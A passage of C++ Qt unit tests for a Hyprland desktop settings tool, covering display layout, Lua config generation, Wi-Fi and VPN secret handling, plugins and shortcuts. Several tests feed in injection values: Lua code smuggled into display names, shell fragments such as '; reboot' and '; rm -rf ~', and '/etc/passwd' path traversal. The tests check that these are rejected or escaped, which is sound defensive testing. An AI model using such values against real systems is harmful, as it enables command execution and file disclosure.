        QVERIFY(readText(store.managedLuaPath()).contains(R"(output = "DP-1", disabled = true)"));
        QCOMPARE(store.act("monitor.restore", {"DP-1", QVariant()}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("DP-1"));
    }

    // The display panel and Settings keep a display's mode, place, scale and
    // rotation in one file, so neither loses what the other set.
    void displaysShareWhatTheDisplayPanelSaves() {
        QTemporaryDir dir;
        FakeSystem sys;
        const Paths paths = pathsIn(dir);
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1","description":"Dell 1","width":3840,"height":2160,"scale":1.5}])");
        Store store(paths, sys.exec());
        const QString shared = paths.state + "/reynard/monitors/settings";
        writeText(shared, "\t\t2\tDell\n");
        QCOMPARE(store.act("monitor.apply", {"desc:Dell 1", QVariantMap{{"mode", "3840x2160@60.00"}, {"position", "0x0"}, {"scale", 1.5}, {"transform", 1}}}), QString());
        QVERIFY(sys.calls.join('\n').contains("reynard-hyprland-monitor-persist DP-1 1.5 3840x2160@60.00 0x0 1"));
        QVERIFY(readText(store.managedLuaPath()).contains("o.monitor_settings.apply(true)"));
        // Undone, the panel's own choice is back rather than gone.
        writeText(shared, "changed");
        QCOMPARE(store.act("monitor.restore", {"desc:Dell 1", QVariant()}), QString());
        QCOMPARE(readText(shared), QString("\t\t2\tDell\n"));
        QCOMPARE(store.act("monitor.reset", {"desc:Dell 1"}), QString());
        QVERIFY(sys.calls.join('\n').contains("reynard-hyprland-monitor-persist --forget DP-1"));
    }

    void luaWritesMonitorKeysMirrorsAndColor() {
        QJsonObject state{{"monitors", QJsonObject{
            {"desc:Dell Inc. U2723QE 1234", QJsonObject{{"mode", "3840x2160@60"}, {"position", "0x0"}, {"scale", 1.5},
                                                       {"vrr", 1}, {"bitdepth", 10}, {"cm", "hdr"},
                                                       {"sdrbrightness", 1.2}, {"sdrsaturation", 3}}},
            {"HDMI-A-1", QJsonObject{{"mode", "1920x1080@60"}, {"position", "2560x0"}, {"scale", 1},
                                     {"mirror", "desc:Dell Inc. U2723QE 1234"}, {"vrr", 7}, {"bitdepth", 12}, {"cm", "evil"}}},
            {"desc:Evil\"); os.execute(\"x", QJsonObject{{"mode", "preferred"}}},
            {"desc:", QJsonObject{{"mode", "preferred"}}}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.monitor({ output = "desc:Dell Inc. U2723QE 1234", mode = "3840x2160@60", position = "0x0", scale = 1.5, vrr = 1, bitdepth = 10, cm = "hdr", sdrbrightness = 1.2 }))"));
        // A mirror has no place of its own, and bad values are left out.
        QVERIFY(lua.contains(R"(hl.monitor({ output = "HDMI-A-1", mode = "1920x1080@60", position = "auto", scale = 1, mirror = "desc:Dell Inc. U2723QE 1234" }))"));
        QVERIFY(lua.contains(R"(output = "desc:Evil\"); os.execute(\"x")"));
        QVERIFY(!lua.contains(R"(output = "desc:")"));
        QVERIFY(!lua.contains("sdrsaturation"));
    }

    void luaWritesWorkspacesAndMainDisplay() {
        QJsonObject state{{"primary", "desc:Dell Inc. U2723QE 1234"},
                          {"workspaces", QJsonObject{{"7", "HDMI-A-1"}, {"6", "HDMI-A-1"}, {"11", "HDMI-A-1"}, {"2", "bad;name"}}}};
        QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(default_monitor = "desc:Dell Inc. U2723QE 1234",)"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "1", monitor = "desc:Dell Inc. U2723QE 1234", default = true }))"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "6", monitor = "HDMI-A-1", default = true }))"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "7", monitor = "HDMI-A-1" }))"));
        QVERIFY(!lua.contains(R"(workspace = "11")"));
        QVERIFY(!lua.contains(R"(workspace = "2")"));
        // Workspace 1 put elsewhere wins over the main display.
        state.insert("workspaces", QJsonObject{{"1", "HDMI-A-1"}});
        lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "1", monitor = "HDMI-A-1", default = true }))"));
        QVERIFY(!lua.contains(R"(monitor = "desc:Dell)"));
    }

    void monitorKeysAreDescriptionsUnlessShared() {
        QVERIFY(Hypr::validMonitorKey("DP-2"));
        QVERIFY(Hypr::validMonitorKey("desc:Samsung Electric Company Odyssey G85SD H1AK500000"));
        QVERIFY(!Hypr::validMonitorKey("desc:"));
        QVERIFY(!Hypr::validMonitorKey("desc:a\nb"));
        QVERIFY(!Hypr::validMonitorKey("DP 2"));
        const QJsonArray live = QJsonDocument::fromJson(R"([
            {"name":"DP-1","description":"Dell U2723QE 1"},
            {"name":"DP-2","description":"Acme Screen"},{"name":"DP-3","description":"Acme Screen"},
            {"name":"eDP-1","description":""}])").array();
        const QHash<QString, QString> keys = Store::monitorKeys(live);
        QCOMPARE(keys.value("DP-1"), QString("desc:Dell U2723QE 1"));
        QCOMPARE(keys.value("DP-2"), QString("DP-2"));
        QCOMPARE(keys.value("DP-3"), QString("DP-3"));
        QCOMPARE(keys.value("eDP-1"), QString("eDP-1"));
    }

    void displaysApplyTogetherAndMoveToTheirDescription() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1","description":"Dell U2723QE 1"},{"name":"HDMI-A-1","description":"LG TV"}])");
        Store store(pathsIn(dir), sys.exec());
        // A choice saved by connector before displays were matched by
        // description.
        QCOMPARE(store.act("monitor.apply", {"DP-1", QVariantMap{{"mode", "preferred"}, {"position", "0x0"}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(output = "DP-1")"));
        QCOMPARE(store.act("monitors.primary", {"DP-1"}), QString());

        const int writes = sys.calls.count("hyprctl reload");
        QCOMPARE(store.act("monitors.apply", {QVariantMap{
                     {"desc:Dell U2723QE 1", QVariantMap{{"mode", "preferred"}, {"position", "1920x0"}}},
                     {"desc:LG TV", QVariantMap{{"mode", "1920x1080@60"}, {"position", "0x0"}}}}}), QString());
        QCOMPARE(sys.calls.count("hyprctl reload"), writes + 1);
        QString lua = readText(store.managedLuaPath());
        QVERIFY(lua.contains(R"(output = "desc:Dell U2723QE 1", mode = "preferred", position = "1920x0")"));
        QVERIFY(lua.contains(R"(output = "desc:LG TV")"));
        QVERIFY(!lua.contains(R"(output = "DP-1")"));
        QVERIFY(lua.contains(R"(default_monitor = "desc:Dell U2723QE 1")"));

        // Mirroring every display leaves none with a picture of its own.
        QVERIFY(store.act("monitors.apply", {QVariantMap{
                    {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:Dell U2723QE 1"}}},
                    {"desc:Dell U2723QE 1", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:LG TV"}}}}}).contains("mirror"));
        QCOMPARE(store.act("monitors.apply", {QVariantMap{
                     {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:Dell U2723QE 1"}}}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(mirror = "desc:Dell U2723QE 1")"));
        QVERIFY(store.act("monitors.apply", {QVariantMap{{"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:LG TV"}}}}})
                    .contains("itself"));

        // Undoing a change with null forgets the display under every name.
        QCOMPARE(store.act("monitors.restore", {QVariantMap{{"desc:LG TV", QVariant()}}}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("LG TV"));
    }

    void workspacesMoveToTheirDisplay() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1","description":"Dell U2723QE 1"},{"name":"HDMI-A-1","description":"LG TV"}])");
        sys.answer("hyprctl -j activeworkspace", R"({"id":2})");
        sys.answer("hyprctl -j workspaces", R"([{"id":2,"monitor":"DP-1"},{"id":6,"monitor":"DP-1"},{"id":7,"monitor":"HDMI-A-1"}])");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", "desc:LG TV"}, {"7", "desc:LG TV"}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(hl.workspace_rule({ workspace = "6", monitor = "desc:LG TV", default = true }))"));
        const QString calls = sys.calls.join('\n');
        QVERIFY(calls.contains(R"(hl.dsp.workspace.move({ workspace = "6", monitor = "desc:LG TV" }))"));
        QVERIFY(!calls.contains(R"(workspace = "7", monitor)"));
        QVERIFY(calls.contains(R"(hl.dsp.focus({ workspace = "2" }))"));
        QVERIFY(store.act("monitors.workspaces", {QVariantMap{{"11", "desc:LG TV"}}}).contains("1 to 10"));
        // Restore Defaults for Displays forgets layout, workspaces, and the
        // main display together.
        QCOMPARE(store.act("monitors.primary", {"desc:LG TV"}), QString());
        QCOMPARE(store.act("monitor.apply", {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"position", "0x0"}}}), QString());
        QCOMPARE(store.resetPane("displays"), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("hl.monitor"));
        QVERIFY(!readText(store.managedLuaPath()).contains("default_monitor"));
        QVERIFY(!readText(store.managedLuaPath()).contains("workspace_rule"));
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", "desc:LG TV"}, {"7", "desc:LG TV"}}}), QString());
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", QString()}, {"7", QString()}}}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("workspace_rule"));
    }

    void identifyMovesEachNumberToItsDisplay() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("monitors.identify", {"DP-1\"); os.execute(\"x"}).contains("Unknown display"));
        QCOMPARE(store.act("monitors.identify", {"HDMI-A.1"}), QString());
        const QString calls = sys.calls.join('\n');
        // Hyprland matches the whole title, which Qt ends with " — Settings".
        QVERIFY(calls.contains(R"(hl.dsp.window.move({ monitor = "HDMI-A.1", window = "title:^den-identify-HDMI-A\\.1( .*)?$" }))"));
        QVERIFY(calls.contains(R"(hl.dsp.window.fullscreen({ mode = "fullscreen", action = "set", window = "title:^den-identify-HDMI-A\\.1( .*)?$" }))"));
        QVERIFY(!readText(store.managedLuaPath()).contains("HDMI"));
    }

    void draggedDisplaysSnapEdgeToEdge() {
        const QRect a(0, 0, 2560, 1440), b(2560, 0, 1920, 1080);
        // Dropped near the right edge: snaps to it, tops lined up.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(2575, 12), 40), (QList<QPoint>{{0, 0}, {2560, 0}}));
        // Dropped on top of the other: pushed out to the nearest side.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(2000, 100), 40), (QList<QPoint>{{0, 0}, {2560, 100}}));
        // Dropped far away: brought back against the nearest edge.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(500, 3000), 40), (QList<QPoint>{{0, 0}, {500, 1440}}));
        // Dropped left of the first: everything shifts to start at 0,0.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(-1930, 0), 40), (QList<QPoint>{{1920, 0}, {0, 0}}));
        // One display always sits at 0,0.
        QCOMPARE(Layout::place({a}, 0, QPoint(300, 300), 40), (QList<QPoint>{{0, 0}}));
    }

    void wifiAndVpnPasswordsNeverGoInArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("nmcli -t -f SSID,SECURITY device wifi list --rescan no", "Cafe:WPA2\nHome\\:5G:WPA3\n");
        sys.answer("nmcli connection add type wifi con-name Cafe ssid Cafe wifi-sec.key-mgmt wpa-psk",
                   "Connection 'Cafe' (11111111-2222-3333-4444-555555555555) successfully added.\n");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QString password = R"(  my "pass" \word  )";
        QCOMPARE(store.act("wifi.connect", {"Cafe", password}), QString());
        // Saved as typed, and not through nmcli at all: not in its
        // arguments, not on its standard input, not in its editor.
        QCOMPARE(sys.secrets, QStringList{"11111111-2222-3333-4444-555555555555 802-11-wireless-security psk " + password});
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid 11111111-2222-3333-4444-555555555555"));
        for (const QString &call : sys.calls) {
            QVERIFY2(!call.contains("pass"), qPrintable(call));
            QVERIFY2(!call.contains("connection edit"), qPrintable(call));
        }
        QVERIFY(sys.inputs.isEmpty());

        // A network secured with WPA3 alone is joined with SAE; one that
        // fails is not left behind as a saved profile.
        sys.answer("nmcli connection add type wifi con-name Home:5G ssid Home:5G wifi-sec.key-mgmt sae",
                   "Connection 'Home:5G' (66666666-2222-3333-4444-555555555555) successfully added.\n");
        sys.answer("nmcli --wait 30 connection up uuid 66666666-2222-3333-4444-555555555555", "Error: Secrets were required", 4);
        QVERIFY(!store.act("wifi.connect", {"Home:5G", "wrong-password"}).isEmpty());
        QVERIFY(sys.calls.contains("nmcli connection delete uuid 66666666-2222-3333-4444-555555555555"));
        QVERIFY(store.act("wifi.connect", {"Cafe", "tab\there!"}).contains("line breaks"));

        // VPN: the user name in vpn.data, the password never near nmcli.
        const QString vpn = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee";
        QCOMPARE(store.act("vpn.credentials", {vpn, "me", "s3cret pass"}), QString());
        QCOMPARE(sys.secrets.last(), vpn + " vpn password s3cret pass");
        for (const QString &call : sys.calls) {
            QVERIFY2(!call.contains("s3cret"), qPrintable(call));
            QVERIFY2(!call.contains("connection edit"), qPrintable(call));
        }
        QVERIFY(sys.inputs.isEmpty());
    }

    void secretErrorsNeverShowThePassword() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.secretError = "failed to set 'password' property: 'hunter22' is invalid";
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QString error = store.act("vpn.credentials", {"aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee", "me", "hunter22"});
        QVERIFY(error.contains("is invalid"));
        QVERIFY(!error.contains("hunter22"));
    }

    void actionsRejectUnsafeArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("bluetooth.connect", {"; reboot"}).contains("Unknown device"));
        QVERIFY(store.act("monitor.apply", {"DP-1;x", QVariantMap{}}).contains("Unknown display"));
        QVERIFY(store.act("launch", {"rm"}).contains("Unknown command"));
        QVERIFY(store.act("background.set", {"/etc/passwd"}).contains("not in the current theme"));
        QVERIFY(store.act("edit", {"/etc/passwd"}).contains("Unknown file"));
        QVERIFY(store.act("edit", {"../../etc/passwd"}).contains("Unknown file"));
    }

    void configFilesListWhereEachPagesFileIs() {
        QTemporaryDir dir;
        FakeSystem sys;
        const Paths paths = pathsIn(dir);
        writeText(paths.config + "/hypr/bindings.lua", "-- mine\n");
        writeText(paths.home + "/.gitconfig", "[user]\n");
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byKey;
        for (const QVariant &v : store.list("configFiles").toList())
            byKey.insert(v.toMap().value("key").toString(), v.toMap());
        // Every key a page names is in the table.
        for (const QString &key : QStringList{"bindings", "input", "looknfeel", "monitors", "hyprsunset", "autostart", "hyprland",
                                   "managed", "shell", "shelltoml", "menu", "screensaver", "about", "mimeapps",
                                   "terminals", "fontconfig", "kitty", "ghostty", "foot", "gitconfig",
                                   "xcompose"})
            QVERIFY2(byKey.contains(key), qPrintable(key));
        QCOMPARE(byKey["bindings"].value("name").toString(), QString("bindings.lua"));
        QVERIFY(byKey["bindings"].value("exists").toBool());
        QVERIFY(!byKey["input"].value("exists").toBool());
        // Files under ~ are shown that way; ~/.config may live elsewhere.
        QCOMPARE(byKey["gitconfig"].value("path").toString(), QString("~/.gitconfig"));
        QVERIFY(byKey["gitconfig"].value("exists").toBool());
        QCOMPARE(byKey["menu"].value("path").toString(), paths.config + "/reynard/extensions/reynard-menu.jsonc");
        QCOMPARE(store.configFilePath("xcompose"), paths.config + "/XCompose");
        // Git's XDG file counts only when there is no ~/.gitconfig.
        writeText(paths.config + "/git/config", "[user]\n");
        QCOMPARE(store.configFilePath("gitconfig"), paths.home + "/.gitconfig");
        QVERIFY(QFile::remove(paths.home + "/.gitconfig"));
        QCOMPARE(store.configFilePath("gitconfig"), paths.config + "/git/config");
        QVERIFY(store.configFilePath("nope").isEmpty());
    }

    // ---- Hidden Wi-Fi, VPN, plugins, the bar ----------------------------------------
    void hiddenNetworksAreJoinedByName() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("nmcli connection add type wifi con-name Secret Lab ssid Secret Lab wifi-sec.key-mgmt wpa-psk 802-11-wireless.hidden yes",
                   "Connection 'Secret Lab' (77777777-2222-3333-4444-555555555555) successfully added.\n");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        QCOMPARE(store.act("wifi.connectHidden", {"Secret Lab", "hunter22"}), QString());
        QCOMPARE(sys.secrets, QStringList{"77777777-2222-3333-4444-555555555555 802-11-wireless-security psk hunter22"});
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid 77777777-2222-3333-4444-555555555555"));
        QVERIFY(!sys.calls.join('\n').contains("hunter22"));
        QCOMPARE(store.act("wifi.connectHidden", {"Open Lab", ""}), QString());
        QVERIFY(sys.calls.contains("nmcli --wait 30 device wifi connect Open Lab hidden yes"));
        QVERIFY(store.act("wifi.connectHidden", {"", ""}).contains("1 to 32"));
        QVERIFY(store.act("wifi.connectHidden", {QString(33, 'x'), ""}).contains("1 to 32"));
    }

    void vpnConnectionsAreListedAndChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString uuid = "0b1c2d3e-4f50-6172-8394-a5b6c7d8e9f0";
        sys.answer("nmcli -t -f NAME,UUID,TYPE,DEVICE,ACTIVE connection show",
                   ("Home:x:802-11-wireless:wlan0:yes\nwork-wg:" + uuid + ":wireguard:work-wg:yes\n"
                    "Office:11111111-2222-3333-4444-555555555555:vpn::no\n").toUtf8());
        sys.answer("nmcli -g vpn.service-type connection show uuid 11111111-2222-3333-4444-555555555555",
                   "org.freedesktop.NetworkManager.openvpn");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QVariantList c = store.list("vpn").toMap().value("connections").toList();
        QCOMPARE(c.size(), 2);
        QCOMPARE(c[0].toMap().value("kind").toString(), QString("wireguard"));
        QVERIFY(c[0].toMap().value("active").toBool());
        QCOMPARE(c[1].toMap().value("kind").toString(), QString("openvpn"));

        QCOMPARE(store.act("vpn.connect", {uuid}), QString());
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid " + uuid));
        QVERIFY(store.act("vpn.delete", {"; rm -rf ~"}).contains("Unknown VPN"));
        QCOMPARE(store.act("vpn.credentials", {uuid, "me", "pw"}), QString());
        QVERIFY(sys.calls.contains("nmcli connection modify uuid " + uuid + " +vpn.data username=me"));
        QVERIFY(sys.calls.contains("nmcli connection modify uuid " + uuid + " +vpn.data password-flags=0"));
        QCOMPARE(sys.secrets, QStringList{uuid + " vpn password pw"});
        QVERIFY(store.act("vpn.credentials", {uuid, "a,b", ""}).contains("commas"));
    }

    void vpnImportsThePickedFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString conf = dir.path() + "/work.conf";
        writeText(conf, "[Interface]\n");
        sys.answers.insert("reynard-file-select --title Choose a VPN configuration --extensions conf",
                           ProcResult{true, 0, conf.toUtf8() + "\n", {}});
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("vpn.import", {"wireguard"}), QString());
        QVERIFY(sys.calls.contains("nmcli connection import type wireguard file " + conf));
        // Closing the chooser without a file is not an error, and imports nothing.
        sys.calls.clear();
        sys.answers.insert("reynard-file-select --title Choose a VPN configuration --extensions ovpn conf", ProcResult{true, 1, {}, {}});
        QCOMPARE(store.act("vpn.import", {"openvpn"}), QString());
        QVERIFY(!sys.calls.join("|").contains("connection import"));
        QVERIFY(store.act("vpn.import", {"pptp"}).contains("Unknown VPN type"));
    }

    void pluginActionsGoThroughReynard() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("plugin.disable", {"reynard.weather"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-disable reynard.weather"));
        QCOMPARE(store.act("plugin.update", {"someone.thing"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-update someone.thing --yes"));
        QVERIFY(store.act("plugin.remove", {"../../etc"}).contains("Unknown plugin"));
        QVERIFY(store.act("plugin.add", {"file:///etc"}).contains("git URL"));
        QCOMPARE(store.act("plugin.add", {"https://github.com/someone/plugin"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-add https://github.com/someone/plugin --enable --yes"));
    }

    void pluginsReadTheirManifests() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/reynard/plugins/me.clock/manifest.json",
                  R"({"id":"me.clock","version":"2.1.0","description":"A clock"})");
        QDir().mkpath(dir.path() + "/config/reynard/plugins/me.clock/.git");
        sys.answer("reynard-plugin-list --json",
                   R"([{"id":"me.clock","name":"Clock","kinds":["bar-widget"],"enabled":true,"firstParty":false}])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap p = store.list("plugins").toList().value(0).toMap();
        QCOMPARE(p.value("version").toString(), QString("2.1.0"));
        QCOMPARE(p.value("description").toString(), QString("A clock"));
        QVERIFY(p.value("git").toBool());
        QVERIFY(p.value("removable").toBool());
    }

    void barLayoutListsSectionsAndWhatIsLeft() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/reynard/shell.json",
                  R"({"bar":{"layout":{"left":["reynard.workspaces"],"right":[{"id":"reynard.audio"},{"id":"reynard.network"}]}}})");
        sys.answer("reynard-plugin-list --json",
                   R"([{"id":"reynard.audio","name":"Audio","kinds":["bar-widget"]},{"id":"reynard.weather","name":"Weather","kinds":["bar-widget"]},{"id":"reynard.osd","name":"OSD","kinds":["service"]}])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap bar = store.list("bar").toMap();
        const QVariantList right = bar.value("sections").toMap().value("right").toList();
        QCOMPARE(right.size(), 2);
        QCOMPARE(right[0].toMap().value("name").toString(), QString("Audio"));
        QCOMPARE(right[1].toMap().value("index").toInt(), 1);
        QCOMPARE(bar.value("sections").toMap().value("left").toList().value(0).toMap().value("id").toString(), QString("reynard.workspaces"));
        const QVariantList available = bar.value("available").toList();
        QCOMPARE(available.size(), 1);
        QCOMPARE(available[0].toMap().value("id").toString(), QString("reynard.weather"));
    }

    void barChangesUseTheShellsCommands() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("bar.move", {"reynard.audio", "right", 2, "left", 0}), QString());
        QVERIFY(sys.calls.contains("reynard-bar move reynard.audio --from-section right --from-index 2 --section left --index 0"));
        QCOMPARE(store.act("bar.add", {"reynard.weather", "centerEnd"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-enable reynard.weather --section centerEnd"));
        QCOMPARE(store.act("bar.remove", {"reynard.weather"}), QString());
        QVERIFY(sys.calls.contains("reynard-plugin-disable reynard.weather"));
        QVERIFY(store.act("bar.move", {"reynard.audio", "right", 0, "middle", 0}).contains("section"));
    }

    // ---- Shortcuts, login items, window rules, Night Shift, and the rest -------
    void keysAreWrittenOneWay() {
        QCOMPARE(Store::normalizeKeys("shift + super + r"), QString("SUPER + SHIFT + R"));
        QCOMPARE(Store::normalizeKeys("ALT+CTRL+comma"), QString("SUPER + CTRL + ALT + COMMA").mid(8));
        QCOMPARE(Store::normalizeKeys("SUPER + code:20"), QString("SUPER + code:20"));
        // As reynard-menu-keybindings lists them.
        QCOMPARE(Store::normalizeKeys("SUPER SHIFT + F"), QString("SUPER + SHIFT + F"));
        QVERIFY(Hypr::validKeys("SUPER + code:20"));
        QVERIFY(!Hypr::validKeys("SUPER + R\"); os.execute(\"x"));
    }

    void shortcutsLoginItemsAndRulesRender() {
        QJsonObject state{
            {"bindings", QJsonArray{QJsonObject{{"keys", "SUPER + E"}, {"description", "Files"}, {"kind", "launch"}, {"value", "org.gnome.Nautilus.desktop"}},
                                    QJsonObject{{"keys", "SUPER + R"}, {"description", "Say \"hi\""}, {"kind", "command"}, {"value", "notify-send hi"}},
                                    QJsonObject{{"keys", "bad keys!"}, {"kind", "command"}, {"value", "x"}},
                                    QJsonObject{{"keys", "SUPER + Z"}, {"kind", "lua"}, {"value", "os.exit()"}}}},
            {"unbinds", QJsonArray{"SUPER + F", "rm -rf"}},
            {"autostart", QJsonArray{QJsonObject{{"command", "syncthing"}}, QJsonObject{{"command", "a\nb"}}}},
            {"windowRules", QJsonArray{QJsonObject{{"class", "^(mpv)$"}, {"float", true}, {"workspace", "3"}, {"width", 800}, {"height", 600}, {"opacity", 0.9}},
                                       QJsonObject{{"class", "x"}, {"workspace", "3; os.exit()"}}}},
            {"nightShift", QJsonObject{{"schedule", true}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.unbind("SUPER + F"))"));
        QVERIFY(!lua.contains("rm -rf"));
        QVERIFY(lua.contains(R"(o.rebind("SUPER + E", "Files", { launch = "org.gnome.Nautilus.desktop" }))"));
        QVERIFY(lua.contains("o.rebind(\"SUPER + R\", \"Say \\\"hi\\\"\", \"notify-send hi\")"));
        QVERIFY(!lua.contains("bad keys") && !lua.contains("os.exit"));
        QVERIFY(lua.contains(R"(o.launch_on_start("syncthing"))"));
        QVERIFY(lua.contains(R"(o.launch_on_start("hyprsunset"))"));
        QVERIFY(!lua.contains("a\\nb"));
        QVERIFY(lua.contains(R"(o.window({ class = "^(mpv)$" }, { float = true, workspace = "3", opacity = "0.90", size = { 800, 600 } }))"));
        QCOMPARE(lua.count("o.window("), 1);
    }

    void shortcutActionsKeepOneEntryPerKeys() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("shortcut.disable", {"super + e"}), QString());
        QCOMPARE(store.act("shortcut.add", {"SUPER + E", "Files", "launch", "nautilus.desktop"}), QString());
        QCOMPARE(store.act("shortcut.add", {"super+e", "Editor", "command", "zeditor"}), QString());
        const QJsonObject state = store.managedState();
        QCOMPARE(state.value("bindings").toArray().size(), 1);
        QCOMPARE(state.value("bindings").toArray()[0].toObject().value("description").toString(), QString("Editor"));
        // Adding a shortcut on keys that were turned off turns them back on.
        QCOMPARE(state.value("unbinds").toArray().size(), 0);
        QVERIFY(store.act("shortcut.add", {"E", "Typing breaker", "command", "x"}).contains("stops typing"));
        QVERIFY(store.act("shortcut.add", {"SHIFT + code:20", "Typing breaker", "command", "x"}).contains("stops typing"));
        QCOMPARE(store.act("shortcut.add", {"F9", "Function key", "command", "x"}), QString());
        QCOMPARE(store.act("shortcut.remove", {"F9"}), QString());
        QVERIFY(store.act("shortcut.add", {"SUPER + E", "", "lua", "x"}).contains("Choose what"));
        QCOMPARE(store.act("shortcut.remove", {"SUPER + E"}), QString());
        QCOMPARE(store.managedState().value("bindings").toArray().size(), 0);
    }

    void loginItemsAndRulesAreManaged() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Syncthing"}), QString());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Again"}), QString());
        QCOMPARE(store.managedState().value("autostart").toArray().size(), 1);
        QVERIFY(store.act("autostart.add", {"  ", ""}).contains("Enter a command"));
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(mpv)$"}, {"float", true}}}), QString());
        QVERIFY(store.act("rule.add", {QVariantMap{{"float", true}}}).contains("Choose an app"));
        QVERIFY(store.act("rule.remove", {5}).contains("gone"));
        QCOMPARE(store.act("rule.remove", {0}), QString());
        QCOMPARE(store.act("autostart.remove", {"syncthing"}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("syncthing"));
    }

    void sessionsAreListedAndChanged() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-session list --json", R"([{"name":"Work","saved":1,"workspaces":2,"apps":[{"name":"Steam","icon":"steam"}]}])");
        sys.answer("reynard-session apps --json", R"([{"id":"steam","name":"Steam","icon":"steam","reopens":true,"how":"quiet"}])");
        const Paths paths = pathsIn(dir);
        writeText(paths.state + "/reynard/current/icons/steam.svg", "<svg/>");
        Store store(paths, sys.exec());
        const QVariantMap sessions = store.list("sessions").toMap();
        QCOMPARE(sessions.value("saved").toList().size(), 1);
        QCOMPARE(sessions.value("earlier").toList().size(), 0);
        QCOMPARE(sessions.value("apps").toList().first().toMap().value("iconFile").toString(), paths.state + "/reynard/current/icons/steam.svg");
        QCOMPARE(store.act("session.save", {" Two words "}), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-session save Two words"));
        QVERIFY(store.act("session.save", {"  "}).contains("Enter a name"));
        QCOMPARE(store.act("session.pick", {""}), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-session pick --last"));
        QCOMPARE(store.act("session.follow", {"Work", true}), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-session follow Work on"));
        QCOMPARE(store.write("startup.fresh", true), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-session fresh on"));
        QCOMPARE(store.write("startup.commands", "daredevil"), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-session commands daredevil"));
    }

    void backstageIsReadAndChanged() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-backstage set plugged", "slow");
        sys.answer("reynard-backstage set learn", "false");
        sys.answer("reynard-backstage rules --json", R"([{"app":"steam","name":"Steam","icon":"steam","hidden":"leave","cores":"fast"},{"app":"gone","name":"gone","icon":""}])");
        const Paths paths = pathsIn(dir);
        writeText(paths.state + "/reynard/current/icons/steam.svg", "<svg/>");
        Store store(paths, sys.exec());
        QCOMPARE(store.read("backstage.plugged"), QVariant("slow"));
